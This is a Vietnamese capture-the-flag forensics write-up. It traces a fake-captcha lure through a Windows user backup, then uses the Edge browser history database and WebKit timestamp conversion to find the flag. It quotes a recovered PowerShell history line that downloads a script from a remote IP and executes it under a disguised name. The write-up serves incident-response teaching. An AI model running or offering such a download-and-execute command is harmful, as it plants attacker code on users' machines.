# Write-up: The click that may have fixed (Forensic)

### 1. Phân tích đề bài
*   **Dữ liệu cung cấp:** Một file backup người dùng Windows (`kurt_backup`) chứa các thư mục như `AppData`, `Desktop`, `NTUSER.DAT`,...
*   **Kịch bản:** Người dùng cố gắng "tải thêm RAM", truy cập một website và bị lừa chạy một đoạn mã PowerShell thông qua captcha giả mạo.
*   **Yêu cầu:** Xác định thời gian cuối cùng website đó được truy cập.
*   **Định dạng Flag:** `CIT{YYYY-MM-DDThh:mm:ssZ}` (Thời gian chuẩn UTC).

### 2. Các bước thực hiện

#### Bước 1: Thu thập thông tin từ PowerShell History
Trước tiên, để xác định chính xác website "độc hại" là trang nào, chúng ta kiểm tra lịch sử dòng lệnh PowerShell của người dùng.
*   **Đường dẫn:** `AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`
*   **Nội dung tìm thấy:**
    ```powershell
    Set-ExecutionPolicy RemoteSigned -Scope CurrentUser
    $p='unewhaven.com'; Test-Connection $p -Count 6 | Out-Null; 
    $j='http://23.179.17.92/az.ps1'; 
    $c=Join-Path $env:APPDATA 'DiskCleaner.ps1'; 
    Start-BitsTransfer -Source $j -Destination $c; & $c
    ```
*   **Phát hiện:** Người dùng đã tải một script từ địa chỉ IP **`23.179.17.92`**. Đây chính là dấu hiệu của website cần tìm.

#### Bước 2: Phân tích lịch sử trình duyệt (Browser History)
Thông tin về thời gian truy cập chính xác nhất nằm trong database của trình duyệt. Vì đây là máy tính Windows 10/11 hiện đại, trình duyệt mặc định thường là Microsoft Edge.
*   **Đường dẫn file:** `AppData\Local\Microsoft\Edge\User Data\Default\History`
*   **Công cụ sử dụng:** DB Browser for SQLite.
*   **Thao tác:**
    1.  Mở file `History` bằng DB Browser.
    2.  Chuyển sang tab **Browse Data** và chọn bảng **urls**.
    3.  Tìm kiếm các bản ghi liên quan đến IP `23.179.17.92`.
    4.  Tại dòng số 10, ta thấy URL: `https://23.179.17.92:5067/` với tiêu đề "Download More RAM!".
    5.  Giá trị tại cột **`last_visit_time`** là: **`13420969646255949`**.

#### Bước 3: Giải mã Timestamp
Giá trị `13420969646255949` là định dạng **Windows Webkit Timestamp** (số micro giây tính từ ngày 01/01/1601). Đây là định dạng chuẩn của các trình duyệt nhân Chromium (Chrome, Edge, Brave...).

*   **Cách tính:**
    1.  Sử dụng công cụ trực tuyến (như [DCode](https://www.digital-detective.net/dcode/)) hoặc dùng Python:
        ```python
        import datetime
        timestamp = 13420969646255949
        epoch_start = datetime.datetime(1601, 1, 1)
        delta = datetime.timedelta(microseconds=timestamp)
        print(epoch_start + delta)
        ```
    2.  **Kết quả:** `2026-04-18 07:07:26.255949`

#### Bước 4: Định dạng Flag
Đề bài yêu cầu định dạng ISO 8601 với ký tự `Z` (UTC) ở cuối:
*   Năm: `2026`
*   Tháng: `04`
*   Ngày: `18`
*   Giờ: `07`
*   Phút: `07`
*   Giây: `26`

**=> Flag: `CIT{2026-04-18T07:07:26Z}`**

---

### 3. Bài học rút ra
*   **Artifact quan trọng:** `ConsoleHost_history.txt` luôn là nơi đầu tiên nên kiểm tra khi nghi ngờ có thực thi mã lệnh.
*   **Browser Analysis:** File `History` của Chrome/Edge là một mỏ vàng thông tin về hành vi người dùng.
*   **Timestamp Conversion:** Cần phân biệt rõ giữa Unix Timestamp (1970) và Webkit Timestamp (1601) để tránh sai lệch kết quả lên đến hàng trăm năm.